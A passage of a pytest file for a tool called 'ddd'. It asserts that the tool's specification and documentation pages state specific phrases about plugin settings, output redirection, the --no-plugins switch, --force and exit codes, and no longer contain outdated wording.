                "a value it changes in place - a list it appends to - is the instance's, and the "
                "hooks after it see the change, as does every comparison ``ddd gui`` runs over the "
                "revision while the revision stands.",
                "Only an archived dictionary, under ``ddd compare --plugin``, has its settings "
                "validated from the block it carries.",
                "A model whose dump does not read back as its block did is handed its settings "
                "in full over a project, and fails or differs wherever its dump is read: in a "
                "hook reading a block from the dictionary, and in the settings of an archived "
                "dictionary.",
                "One that cannot validate its own dump fails there, the settings of an archive a "
                "usage error naming the plugin: one requiring a field its dump leaves out "
                "(``Field(exclude=True)``), one with a ``strict`` enum or date, which the dump "
                "writes as a string, one whose serializer changes the shape of a value, and one "
                "whose validator refuses what it hands back.",
                "One whose dump validates into another value - its validator changes what it is "
                "given, and takes what it handed back - reads a value nobody stated, and fails "
                "nothing.",
            ),
            (
                "what it is given, a ``strict``",
                "``settings``, the project block validated against ``project_model``",
                "and fails wherever its dump is read",
                "``settings``, the candidate's; ``bag``",
                "The settings a hook is handed are never read back",
                "``settings`` is validated from the block the project states;",
                "one whose validator does not hand back what it is given fails nothing",
                "and a hook that assigns to it has changed it for the hooks after it",
            ),
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_which_block_a_hook_s_settings_come_from(self, page: str) -> None:
        text, phrases, stale = self.SAID[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"
        for phrase in stale:
            assert phrase not in said, f"{page} still says: {phrase!r}"


class TestWhatIsRedirectedAndWhatIsNot:
    """5:I4, 9:M2. What a plugin prints while its module is imported, or while one of its models
    validates, goes to stderr as a hook's does, and the pages say what that covers: what is
    redirected (``sys.stdout``), what stays the plugin's to keep off standard output (a child
    process, ``os.write(1, ...)``, ``sys.__stdout__``, on the wire of ``ddd lsp`` too), that under
    ``dump --format json`` a hook's print shares standard error with the findings document, and
    that the redirect binds ``sys.stdout`` for every thread while it lasts."""

    SAID: ClassVar[dict[str, tuple[str, tuple[str, ...], tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                "The same binding holds wherever DDD runs a plugin's own code: while its module "
                "is imported, while a block or the settings are validated against, or copied "
                "from, one of its models, and while the schema of its models is rendered.",
                "What is bound is `sys.stdout`, and no more:",
                "a child process the plugin starts without capturing its output, a write to "
                "descriptor 1 (`os.write(1, ...)`) and a write to `sys.__stdout__` still reach "
                "standard output, inside the document, and on the wire of `ddd lsp` between two "
                "messages, and are the plugin's to keep off it.",
                "so it holds for every thread of the process while it lasts,",
                "Under `ddd dump --format json` standard error carries the findings document, so "
                "what a hook prints shares it, ahead of the document.",
            ),
            (),
        ),
        "docs/plugins.rst": (
            PAGES["docs/plugins.rst"],
            (
                "and so does everything else of the plugin's that DDD runs: the module while it "
                "is imported, so a ``print`` at the top of it, or a banner an imported library "
                "prints, is caught; every validation against, and copy of, one of its models, so "
                "a ``print`` in a ``@field_validator`` or a ``@model_validator`` is too; and the "
                "rendering of their schema by ``ddd schema --plugin``.",
                "What is redirected is ``sys.stdout``: a ``print``, and anything else that "
                "writes to it.",
                "a child process that inherits the descriptor",
                "(``subprocess.run(...)`` without ``capture_output=True`` or a ``stdout=`` of "
                "its own), a write to the descriptor itself (``os.write(1, ...)``), and a write "
                "to the interpreter's own handle (``sys.__stdout__``).",
                "Under ``ddd dump --format json`` the findings document goes to standard error, "
                "as the dictionary takes standard output, so what a hook prints shares standard "
                "error with it, ahead of the document,",
                "``sys.stdout`` is bound for every thread of the process while the plugin's code "
                "runs, not only the one running it,",
            ),
            (),
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            (
                "A plugin's ``print`` is bound to standard error, so it never lands on the "
                "wire, but a child process of its own or a write to descriptor 1 is not, and "
                "corrupts the stream between two messages",
            ),
            (),
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_what_is_redirected_and_what_is_not(self, page: str) -> None:
        text, phrases, stale = self.SAID[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"
        for phrase in stale:
            assert phrase not in said, f"{page} still says: {phrase!r}"


class TestWhatTheRunReadIsNeverWrittenOver:
    """What a run's reads hold, and the commands that refuse to write over them, is on both
    pages: the files a run read, the artefacts held to them, a dry run included, and the two
    commands that read no description and refuse the name of one."""

    SAID: ClassVar[dict[str, tuple[str, tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                "a path an artefact of the run is written to is refused, as is one the run read "
                "- a description or a plugin, the image, the address map, the a2l module "
                "fragment or any template under the template directory, at any depth - a dry run "
                "refusing it as a run does",
                "`ddd generate --dictionary` and an artefact of `ddd generate` each refuse one, "
                "as `ddd build-info -o` refuses the description it names, and `ddd schema -o` "
                "and `ddd build-info -o` refuse any path named `*.ddd.json`",
            ),
        ),
        "docs/command_line_interface.rst": (
            COMMAND_LINE_INTERFACE,
            (
                "``generate --dictionary`` and an artefact of ``generate`` each refuse one, "
                "naming it, since nothing DDD writes is ever a file it read: a description or a "
                "plugin, the image, the address map, the a2l module fragment, any template under "
                "``-t`` at any depth, on a dry run as well; ``build-info -o`` refuses the "
                "description it names, and it and ``schema -o`` any path named ``*.ddd.json``",
            ),
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_it(self, page: str) -> None:
        text, phrases = self.SAID[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"


class TestAnErrorOfTheFirstStageLeavesNoDictionary:
    """Reading and validating the files is the first stage and the analysis the second: an
    error of the first leaves nothing analysed and nothing for ``--force`` or ``dump``
    to write, and each page that speaks of the dictionary or of ``--force`` says so."""

    SAID: ClassVar[dict[str, tuple[str, tuple[str, ...], tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                "A run has two stages. The first stage reads every file and validates it "
                "against its format and the vocabularies' entries; an error there stops the "
                "second, so that nothing is analysed, no dictionary is resolved and `--force` "
                "has nothing to write",
                "left as it was where there is no dictionary to write: an error of the first "
                "stage ([section 4](#4-consistency-checks)) leaves none. Past that stage "
                "findings do not hold the dictionary back",
                "unless `--force` asks for the outputs anyway, which it can only where the "
                "analysis ran: an error of the first stage ([section 4](#4-consistency-checks)) "
                "leaves no dictionary and nothing to write",
            ),
            (
                "whatever was reported",
                "that is where the root itself could not be read",
            ),
        ),
        "docs/command_line_interface.rst": (
            COMMAND_LINE_INTERFACE,
            (
                "``--force`` generates in spite of the errors of the analysis; a file that "
                "cannot be read or does not fit its format leaves no dictionary, and nothing "
                "to generate",
                "the presence of the file - once the files were read and validated",
                "An error in reading or validating a file leaves no dictionary and so no file",
                "asks for them with ``--force``, which the errors of the analysis allow and "
                "those of reading or validating a file do not",
            ),
            (
                "generates in spite of errors",
                "Only a root that cannot be read leaves the file as it was",
            ),
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_it(self, page: str) -> None:
        text, phrases, stale = self.SAID[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"
        for phrase in stale:
            assert phrase not in said, f"{page} still says: {phrase!r}"


class TestEveryPageSaysWhatForceCannotWrite:
    """``--force`` writes what the analysis resolved; no page says it generates in spite of
    errors without saying that a file that cannot be read or checked leaves nothing to write."""

    SAID: ClassVar[dict[str, tuple[str, tuple[str, ...], tuple[str, ...]]]] = {
        "docs/getting_started.rst": (
            PAGES["docs/getting_started.rst"],
            (
                "``--force`` generates in spite of the errors of the analysis, using the "
                "producer's definition wherever the components disagree, and still exits with "
                "1; a file that cannot be read or does not fit its format leaves no "
                "dictionary, and nothing to generate",
            ),
            ("``--force`` generates in spite of the errors, using",),
        ),
        "docs/generated_artefacts.rst": (
            PAGES["docs/generated_artefacts.rst"],
            (
                "``--force`` overrides that refusal where the checks ran - a file that cannot "
                "be read or does not fit its format leaves no dictionary to hand over - for "
                "the case where somebody needs to look at the output",
            ),
            ("``--force`` overrides that refusal for the case",),
        ),
        "docs/consistency_checks.rst": (
            CONSISTENCY_CHECKS,
            (
                "unless it is told to with ``--force``, which the errors of the checks allow "
                "and those of reading or validating a file do not:",
                "unless ``--force`` was given and the files were read and validated, an error "
                "of that leaving nothing to write.",
            ),
            ("wrote nothing, unless ``--force`` was given.",),
        ),
        "docs/faq.rst": (
            PAGES["docs/faq.rst"],
            (
                "writes the artefacts despite the errors of the analysis and still exits with "
                "1; a file that cannot be read or does not fit its format leaves nothing to "
                "write",
            ),
            ("writes the artefacts despite the errors and still",),
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_it(self, page: str) -> None:
        text, phrases, stale = self.SAID[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"
        for phrase in stale:
            assert phrase not in said, f"{page} still says: {phrase!r}"


class TestARunThatRunsNoPlugin:
    """1:I15. ``--no-plugins`` imports no plugin a description names and reports each entry naming
    one as ``plugin-skipped``: the specification, the check reference and the plugin
    page say what such a run does, and the parser offers it where they say."""

    SAID: ClassVar[dict[str, tuple[str, tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                "A run given `--no-plugins` ([section 7](#7-tool-interface)) runs none: no module "
                "a description names is imported, and each entry of a `plugins` list is reported "
                "as `plugin-skipped`, a warning, at the entry "
                "([section 4](#4-consistency-checks)), so that plugin's checks do not run and its "
                "blocks are not validated.",
                "A read that skipped one - each side of a comparison being a read of its own - "
                "carries a block naming no loaded plugin into the dictionary as written rather "
                "than reporting it as `unknown-extension`, since which plugin owns a block is "
                "known only once the plugins are imported, and the dictionary's `plugins` names "
                "none that was skipped.",
                "where a plugin the run names was skipped, which checks it registers is not known, "
                "and the override is accepted unverified;",
                "- `plugin-skipped`: a project names a plugin ([section 3.11](#311-plugins)) that "
                "the run did not import, as `--no-plugins` asks, so its checks did not run and its "
                "blocks were not validated: reported once for each entry of a `plugins` list, at "
                "the entry. A read that skipped one carries a block naming no loaded plugin into "
                "the dictionary as written rather than reporting it as `unknown-extension`.",
                "under `--no-plugins`, one named as a module is listed only where its name holds "
                "no dot, since the finder imports the packages above a dotted name to locate it;",
                "`ddd check`, `ddd list`, `ddd dump`, `ddd sources`, `ddd compare` and `ddd lsp` "
                "take `--no-plugins`, which imports none of the plugins a project names and "
                "reports each as `plugin-skipped` ([section 3.11](#311-plugins)), on both sides of "
                "a comparison: `ddd check --baseline` applies it to the baseline as to the "
                "project, a baseline's finding prefixed as its carried errors are and graded as "
                "the run grades its own, and `ddd compare` refuses `--plugin` beside it as a usage "
                "error, before anything is read; `ddd lsp` applies it to every read it makes "
                "([section 7.2](#72-editor-integration)). `ddd generate`, `ddd artefacts` and "
                "`ddd gui` do not take it, each running what the project names as a build does.",
                "Given `--no-plugins`, it imports no plugin a description names at any read it "
                "makes - a build's project, a description read to find out whether it includes an "
                "opened file, the opened file itself - and publishes each entry naming one as "
                "`plugin-skipped` ([section 3.11](#311-plugins)).",
                "the server runs the plugins of every project it analyses "
                "([section 3.11](#311-plugins)), so opening a repository is running its python, "
                "and that is a decision the reader makes, not the extension. A server started with "
                "`--no-plugins` runs none of them.",
                "which beside a project candidate is a usage error, because the project names its "
                "own, and so is it beside `--no-plugins`, which runs none on either side;",
                "a compared dictionary recording a plugin that is not among the candidate's "
                "plugins is `missing-plugin` ([section 4.1](#41-comparing-two-deliveries)), save "
                "one the baseline records while the candidate's read skipped a plugin, which may "
                "be that one.",
                "A plugin the candidate names and its read skipped (`--no-plugins`) is not "
                "missing: a plugin's name is known once it ran, so while the candidate's read "
                "skipped one, none is reported for a plugin the baseline records, any of them "
                "being possibly that one, and `plugin-skipped` says that it did not run.",
                "The one exception is `plugin-skipped`, which a run given `--no-plugins` files for "
                "a plugin the baseline names ([section 3.11](#311-plugins)): carried and prefixed "
                "alike, it is graded as this run grades its own findings, since that the plugin "
                "did not run is this run's doing rather than the baseline's.",
            ),
        ),
        "docs/consistency_checks.rst": (
            CONSISTENCY_CHECKS,
            (
                "* - ``plugin-skipped`` - warning - a project names a :doc:`plugin <plugins>` that "
                "the run did not import, as ``--no-plugins`` asks, so its checks did not run and "
                "its blocks were not validated: one finding for each entry of a ``plugins`` list, "
                "at the entry. A read that skipped one carries a block naming no loaded plugin "
                "into the dictionary as written rather than reporting it as "
                "``unknown-extension``.",
                "Where a plugin the run names was skipped (``--no-plugins``), which checks it "
                "registers is not known, and an override naming a plugin's check is accepted "
                "unverified.",
            ),
        ),
        "docs/comparing_deliveries.rst": (
            COMPARING_DELIVERIES,
            (
                "``missing-plugin`` - a compared dictionary records a plugin that is not among "
                "the candidate's, so that plugin's comparison rules did not run; while the "
                "candidate's read skipped a plugin (``--no-plugins``), none is reported for a "
                "plugin the baseline records, which may be the one skipped",
                "``ddd compare`` and ``ddd check --baseline`` take ``--no-plugins``, which runs "
                "none of the plugins a description on either side names (:doc:`plugins`): each "
                "entry naming one is reported as ``plugin-skipped``, a baseline's under the ``in "
                "the baseline:`` prefix, and ``ddd compare`` refuses ``--plugin`` beside it, "
                "before anything is read.",
                "the ``plugin-skipped`` of a run given ``--no-plugins``, carried and prefixed "
                "alike but graded as the run grades its own findings, since that the baseline's "
                "plugin did not run is the run's doing.",
            ),
        ),
        "docs/command_line_interface.rst": (
            COMMAND_LINE_INTERFACE,
            (
                "a fixed check overridden, ``--plugin`` given to ``ddd compare`` beside "
                "``--no-plugins``, or a missing ``-t`` where the c sources are part of the run - "
                "raised before any analysis,",
                "holding back the checks that need the rest of the project. With "
                "``--no-plugins`` it runs none of the plugins the project names, nor, with "
                "``--baseline``, the baseline's.",
                "for migrating datasets and recordings. ``--no-plugins`` runs none of the plugins "
                "a description on either side names, and is refused beside ``--plugin``.",
                "held back as ``check --standalone`` holds them. ``--no-plugins`` runs none of the "
                "plugins the project names, as it does for ``check``.",
                "``--standalone`` dumps a component on its own, as it does for ``list``, and "
                "``--no-plugins`` runs none of the plugins the project names.",
                "It reports its findings without letting them change its exit code. With "
                "``--no-plugins`` it imports none of the plugins the project names, and leaves "
                "out a plugin named by a dotted module name, since locating its file imports the "
                "packages above it.",
                "see :doc:`editor_integration`. ``ddd lsp --no-plugins`` runs none of the plugins "
                "the projects name, at any read the server makes.",
            ),
        ),
        "docs/plugins.rst": (
            PAGES["docs/plugins.rst"],
            (
                "Under ``--no-plugins``, which imports none of them, a module named without a dot "
                "is listed by the file the finder locates for it, and a dotted name is left out, "
                "since locating its file imports the packages above it.",
                "While a plugin the run names was skipped (``--no-plugins``), which checks it "
                "registers is not known, and an override naming a plugin's check is accepted "
                "unverified.",
                "Only ``--no-plugins`` runs none, on ``ddd check``, ``ddd list``, ``ddd dump``, "
                "``ddd sources`` and ``ddd compare``, both sides of a comparison alike, and on "
                "``ddd lsp``, at every read the server makes: no module a description names is "
                "imported, each entry naming one is reported as "
                "``plugin-skipped``, a warning, and its blocks are carried into the dictionary as "
                "written, neither validated nor reported as ``unknown-extension``. ``ddd "
                "generate``, ``ddd artefacts`` and ``ddd gui`` do not take it, each running what "
                "the project names as a build does.",
            ),
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            (
                "Started as ``ddd lsp --no-plugins``, the server runs none of them: no plugin a "
                "description names is imported, at any read the server makes, and each entry "
                "naming one is drawn as ``plugin-skipped``, a warning, its checks not run and its "
                "blocks not validated.",
                "usage: ddd lsp [-h] [-b DIR] [--no-plugins]",
                "--no-plugins import none of the plugins the project names, reporting each as "
                "plugin-skipped, a warning: its checks do not run and its blocks are not "
                "validated; at every read the server makes",
            ),
        ),
    }

    STALE: ClassVar[dict[str, tuple[str, ...]]] = {
        "SPEC.md": (
            "unless it was started with `--no-plugins`, which runs none",
            "Where one was skipped, a block naming no loaded plugin",
        ),
        "docs/consistency_checks.rst": ("Where one was skipped, a block naming no loaded plugin",),
    }
    """What a page said of the switch before it said it as above."""

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_what_a_run_given_no_plugins_does(self, page: str) -> None:
        text, phrases = self.SAID[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"
        for phrase in self.STALE.get(page, ()):
            assert phrase not in said, f"{page} still says: {phrase!r}"

    def test_the_commands_that_take_it_are_those_the_pages_name(self) -> None:
        """Decision M7: ``ddd generate``, ``ddd artefacts`` and ``ddd gui`` run what the project
        names, as a build does."""
        assert commands_with("--no-plugins") == [
            "check",
            "compare",
            "dump",
            "list",
            "lsp",
            "sources",
        ]

    HELP: ClassVar[str] = (
        "import none of the plugins the project names, reporting each as plugin-skipped, a "
        "warning: its checks do not run and its blocks are not validated"
    )
    """What ``--help`` says of the option on every command over a project."""

    @pytest.mark.parametrize("command", ["dump", "list"])
    def test_the_help_says_what_it_does(self, command: str) -> None:
        assert option_help(command, "--no-plugins") == self.HELP

    def test_the_help_of_check_says_it_reaches_the_baseline(self) -> None:
        assert option_help("check", "--no-plugins") == (
            f"{self.HELP}; with --baseline, the baseline's too, reported as the baseline's"
        )

    def test_the_help_of_the_server_says_it_reaches_every_read(self) -> None:
        assert option_help("lsp", "--no-plugins") == f"{self.HELP}; at every read the server makes"

    def test_the_help_of_compare_says_it_reaches_either_side_and_not_plugin(self) -> None:
        assert option_help("compare", "--no-plugins") == (
            f"{self.HELP}; a description on either side runs none, the baseline's reported as "
            "the baseline's, and --plugin is refused beside it"
        )

    def test_the_help_of_sources_says_what_it_leaves_out(self) -> None:
        assert option_help("sources", "--no-plugins") == (
            f"{self.HELP}; a plugin named by a dotted module name is then left out of the "
            "listing, since locating its file imports the packages above it"
        )


class TestWhereAReaderMeetsThatAProjectsPluginsRun:
    """12:M6. Naming a plugin runs its module, and a reader meets that where
    ``ddd check --help`` is read: with the switch that keeps it from happening."""

    def test_the_description_of_check_says_that_a_projects_plugins_run(self) -> None:
        commands = next(
            action
            for action in _build_parser()._actions
            if isinstance(action, argparse._SubParsersAction)
        )
        description = commands.choices["check"].description
        assert description == (
            "Verifies the consistency of the interfaces of a project. A project's plugins run: "
            "every module the project names is imported, unless --no-plugins is given."
        )


class TestTheRulesOfAMissingPluginAfterTheSwitch:
    """1:I15. A read that skipped a plugin files no ``missing-plugin`` for a plugin the baseline
    records, and every home of the rule, the registry's summary, the check reference, the plugin
    page and the comparison page, says so, and none says a plugin of the
    run was loaded where ``--no-plugins`` skipped it."""

    MISSING: ClassVar[str] = (
        "a compared dictionary records a plugin that is not among the candidate's, so that "
        "plugin's comparison rules did not run; none is filed while the candidate's read skipped "
        "a plugin"
    )
    """The registry's wording, as ``ddd checks`` prints it."""

    def test_the_registry_says_when_no_missing_plugin_is_filed(self) -> None:
        assert CHECKS["missing-plugin"].description == self.MISSING

    PAGES_SAID: ClassVar[dict[str, tuple[str, ...]]] = {
        "docs/consistency_checks.rst": (
            "a compared dictionary records a plugin that is not among the candidate's, so that "
            "plugin's comparison rules did not run, save while the candidate's read skipped a "
            "plugin (``--no-plugins``), which may be that one.",
        ),
        "docs/plugins.rst": (
            "A compared dictionary that records a plugin that is not among the candidate's is "
            "``missing-plugin``, a warning saying that plugin's rules did not run, so that a "
            "comparison can never silently skip one, save while the candidate's read skipped a "
            "plugin (``--no-plugins``), which may be that one;",
            "Unless ``--no-plugins`` skipped it, a plugin only the baseline names is one the run "
            "did load",
        ),
        "SPEC.md": (
            "Each side given as a description runs the plugins it names for its own analysis "
            "(a run given `--no-plugins` runs none);",
        ),
        "docs/comparing_deliveries.rst": (
            "A promotion of this run does not make one of them an error, and a ``-W`` that "
            "relaxes the check relaxes it. The one exception is the ``plugin-skipped`` of a run "
            "given ``--no-plugins``, carried and prefixed alike but graded as the run grades its "
            "own findings, since that the baseline's plugin did not run is the run's doing.",
        ),
        "docs/command_line_interface.rst": (
            "``--no-plugins`` runs none of the plugins the project names.",
            "With ``--no-plugins`` it imports none of the plugins the project names, and leaves "
            "out a plugin named by a dotted module name",
        ),
    }

    STALE: ClassVar[dict[str, tuple[str, ...]]] = {
        "docs/consistency_checks.rst": (
            "a compared dictionary records a plugin that is not among the candidate's, so that "
            "plugin's comparison rules did not run. Once per plugin",
        ),
        "docs/plugins.rst": ("A plugin only the baseline names is one the run did load",),
        "docs/comparing_deliveries.rst": (
            "Beside them is carried the ``plugin-skipped``",
            "the run's doing. A candidate given as a description",
        ),
        "docs/command_line_interface.rst": ("runs none of its plugins", "it imports none of them"),
    }
    """What a page said before it said it as above."""

    @pytest.mark.parametrize("page", sorted(PAGES_SAID))
    def test_the_page_says_it(self, page: str) -> None:
        said = flattened(PAGES[page] if page != "SPEC.md" else SPEC)
        for phrase in self.PAGES_SAID[page]:
            assert phrase in said, f"{page} no longer says: {phrase!r}"
        for phrase in self.STALE.get(page, ()):
            assert phrase not in said, f"{page} still says: {phrase!r}"


class TestWhatAClosedPipeEndsARunAt:
    """19:I3 and 9:M1. A reader that stops reading takes nothing of the verdict with it, and a
    standard error that loses its reader is never 0: SPEC 7 and the command line page say so, of
    a reader gone before the first line too, and neither says any longer that a closed pipe ends
    every run at 0."""

    SAID: ClassVar[dict[str, tuple[str, ...]]] = {
        "SPEC.md": (
            "A closed pipe is not this run's error, and it changes no verdict either: a reader of "
            "the tool's standard output that stops reading - `ddd schema component | head -1` - "
            "or is gone before the first line ends the run at the code it would have ended at had "
            "the reader read on, so that a check of a project with errors still fails under `set "
            "-o pipefail` however early its reader stopped, and a command with no verdict to keep "
            "- `schema`, `checks`, `cmake-dir`, `--version` and `--help` among them - ends at 0.",
            "A standard error whose reader has gone by the time the run writes its report there "
            "is never 0, since that report was not made: the run ends at 1 where it would have, "
            "and at 2 otherwise.",
        ),
        "docs/command_line_interface.rst": (
            "A run that found no error ends at ``2`` as well when the report it owed on standard "
            "error could not be written there, its reader gone (below).",
            "A reader that stops reading is not an error either, and it takes nothing of the "
            "verdict with it.",
            "Whether the reader of standard output stops early - ``ddd check project.ddd.json "
            "--format json | head -1`` - or is gone before the first line, the run ends at the "
            "code it would have ended at had the reader read on: ``1`` for a project with errors, "
            "so that a gate under ``set -o pipefail`` still fails it however early its reader "
            "stopped, and ``0`` for a clean one and for a command with no verdict to keep, such as "
            "``ddd schema component | head -1``.",
            "A standard error whose reader has gone by the time the run writes its report there "
            "is never ``0``, since that report was not made: the run ends at ``1`` where it would "
            "have, and at ``2`` otherwise.",
            "Windows reports a pipe nobody reads any more as an invalid argument, and the run "
            "reads it there as the closed pipe it is.",
        ),
    }

    STALE: ClassVar[dict[str, str]] = {
        "SPEC.md": "ends the run at 0 and in silence",
        "docs/command_line_interface.rst": "ends at ``0`` and in silence",
    }
    """What each said before: a closed pipe ended every run at 0."""

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_what_a_closed_pipe_ends_a_run_at(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        for phrase in self.SAID[page]:
            assert phrase in said, f"{page} no longer says: {phrase!r}"
        assert self.STALE[page] not in said, f"{page} still says: {self.STALE[page]!r}"


class TestWhatAPluginHandsBackIsStated:
    """What the loader and the hooks refuse of what a plugin hands back is said where a plugin's
    author reads it: the specification, the plugin page and, for the code the run ends at, the
    command line page."""

    STATED: ClassVar[dict[str, tuple[str, ...]]] = {
        "SPEC.md": (
            "a name ending in a newline matching none",
            "whatever it raises but the user's own interrupt",
            "a `.py` path the system refuses to resolve, one holding a NUL for instance",
            "The bag holds a finding to its shape where it is added",
            "whose `path` is a `Path`, whose `pointer` is a string and whose `line` and `column` "
            "are integers or `None`",
            "A `check` or `compare` hook returns nothing",
            "What the bag's `add` hands back is the one thing it may return",
            "a finding the bag never recorded is still refused",
            "An `Exception` that no command reports in words ends the run at 2 with one line, "
            "`ddd: unexpected` and its type, followed by its traceback under `DDD_TRACEBACK` "
            "alone ([section 3.11](#311-plugins)), rather than at 1",
            "that cannot be found, or by a path the system refuses to resolve",
            "or raises when its `PLUGIN` is read",
            "`[a-z][a-z0-9]*(-[a-z0-9]+)*`, as a whole",
            "The `name` and the `generate` of the backend a hook returns are read once",
            "The files of a plugin's backend are recorded in the manifest of the output directory "
            "([section 5](#5-generated-artefacts)) under the plugin's name, whatever name the "
            "backend gives itself",
        ),
        "docs/plugins.rst": (
            "A finding is held to its shape where the bag takes it",
            "nor is a ``Location`` whose ``path`` is a string",
            "A ``check`` or ``compare`` hook returns nothing",
            "What ``add`` hands back is the one thing a hook may return",
            "a finding the bag never recorded, made by hand or filed in another bag, is still "
            "refused",
            "a module-level ``__getattr__`` that raises",
            "is ``plugin-not-found``, as a path to nothing is",
            "a name ending in a newline is refused",
            "An ``Exception`` that no command reports in words ends ``ddd`` at exit code ``2`` "
            "with one line, ``ddd: unexpected`` and the type, rather than at ``1``",
            "The ``name`` and the ``generate`` of the backend a ``backend`` hook returns are read "
            "once",
            "recorded in the output directory's manifest under the plugin's name, the one "
            "``ddd generate`` takes, whatever its backend's own ``name`` says",
        ),
        "docs/command_line_interface.rst": (
            "raised an ``Exception`` no command reports in words ends at ``2`` too, with one line, "
            "``ddd: unexpected`` and the type of the exception, followed by its traceback where "
            "``DDD_TRACEBACK`` is set (see :doc:`plugins`), rather than at ``1``",
        ),
    }

    @pytest.mark.parametrize("page", sorted(STATED))
    def test_the_page_says_it(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        for phrase in self.STATED[page]:
            assert phrase in said, f"{page} no longer says: {phrase!r}"


class TestStandaloneHoldsBackAPluginsCheckToo:
    """``--standalone`` holds back a registered check that needs every component, a plugin's
    included (9:M12), and the pages that name what it holds back say so."""

    SAID: ClassVar[dict[str, tuple[str, ...]]] = {
        "SPEC.md": (
            "and each check a plugin registers as needing every component "
            "(`needs_every_component`, [section 3.11](#311-plugins)), are the checks held back "
            "by `--standalone`",
            "A plugin's check is held back whether or not its severity can be changed; a `-W` "
            "naming one whose severity can be changed, on the same run, as one naming a built-in "
            "check does, asks for it back, and a `-W` naming one whose severity cannot be changed "
            "is the usage error an override of a fixed check is ([section 3.11](#311-plugins)).",
            "and every plugin check registered as needing one ([section 4](#4-consistency-checks))",
            "and a plugin's check registered as needing one, held back",
        ),
        "docs/consistency_checks.rst": (
            "A check a plugin registers with ``needs_every_component`` is held back with them "
            "(see :doc:`plugins`).",
        ),
        "docs/editor_integration.rst": (
            "A plugin's check that declares it needs every component is held back with them.",
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_it(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        for phrase in self.SAID[page]:
            assert phrase in said, f"{page} no longer says: {phrase!r}"


class TestCheckInfosFlagsAreStated:
    """What ``overridable``, ``needs_every_component`` and ``comparison`` do for a plugin's
    check is said on the plugin page (9:M12), and the registry's line for ``missing-producer``
    says that a comparison files it as well."""

    SAID: ClassVar[tuple[str, ...]] = (
        "A ``CheckInfo`` is an identifier, a default severity and a description, then three flags",
        "A check declared with ``overridable=False`` is reported at its default severity, and a "
        "``-W`` naming it is a usage error once the project is read, the one a ``-W`` naming a "
        "fixed built-in check is;",
        "``--strict`` still reports a fixed warning as an error",
        "marks a check that reaches the wrong answer when it is not shown every component of a "
        "project",
        "A ``-W`` naming it on the same run asks for it back, unless it is declared "
        "``overridable=False``, which a ``-W`` cannot name.",
        "marks a check that grades a difference between two deliveries, which a plugin's "
        "``compare`` hook files, rather than one project",
    )

    def test_the_plugin_page_says_what_each_flag_does(self) -> None:
        said = flattened(PAGES["docs/plugins.rst"])
        for phrase in self.SAID:
            assert phrase in said, f"docs/plugins.rst no longer says: {phrase!r}"

    def test_a_fixed_plugin_check_is_what_the_page_says(self) -> None:
        """The two sentences on ``overridable``, as the policy holds them (7:M6): a ``-W`` naming
        a fixed check is refused once the plugin registered it, in the words a fixed built-in
        check's is."""
        info = CheckInfo("p/c", Severity.WARNING, "d", overridable=False)
        assert SeverityPolicy().resolve("p/c", info) is Severity.WARNING
        with pytest.raises(UnknownCheckError, match=r"^the severity of check 'p/c' cannot be "):
            SeverityPolicy.from_strings(["p/c=ignore"]).verify({"p/c": info})
        assert SeverityPolicy(strict=True).resolve("p/c", info) is Severity.ERROR

    def test_the_plugin_page_says_a_default_severity_is_a_severity(self) -> None:
        """7:M6, as the entry holds it where it is made."""
        assert (
            'The default severity is a ``Severity``: ``"warning"`` is a string, which the '
            "``CheckInfo`` refuses with a ``TypeError`` as it is made, so the module making it "
            "fails to import and the project naming the plugin is ``plugin-invalid``, with the "
            "reason."
        ) in flattened(PAGES["docs/plugins.rst"])
        with pytest.raises(TypeError, match=r"^the default severity of check 'p/c' must be a "):
            CheckInfo("p/c", "warning", "d")  # type: ignore[arg-type]

    def test_the_registry_says_a_comparison_files_missing_producer_too(self) -> None:
        said = CHECKS["missing-producer"].description
        assert said.startswith("an input variable is written by nobody, which a comparison also")
        assert (
            "an object whose producer the candidate lost while a component still reads it" in said
        )


class TestEveryHomeOfAPluginsFixedCheckSaysIt:
    """7:M6, pinned by claim in each home: an override naming a check a plugin registers as fixed
    is the usage error an override of a fixed built-in check is, the language server's
    ``plugin-invalid``, and a default severity that is no ``Severity`` is a malformed plugin."""

    SAID: ClassVar[dict[str, tuple[str, ...]]] = {
        "SPEC.md": (
            "a check registered twice, or a check whose default severity is no `Severity` - "
            '`"warning"` is a string - which its `CheckInfo` refuses as it is made, so that the '
            "module making it fails to import, with the reason.",
            "one that no loaded plugin registers is then the usage error an unknown built-in check "
            "is, and one naming a check its plugin registers as fixed (`overridable` false) the "
            "usage error an override of a fixed built-in check is.",
            "A record whose severities name a plugin's check that no plugin of the project "
            "registers, or change the severity of one its plugin registers as fixed, is reported "
            "as a `plugin-invalid` finding at the project file,",
            "and a build relaxing a fixed check like a build that relaxed it.",
        ),
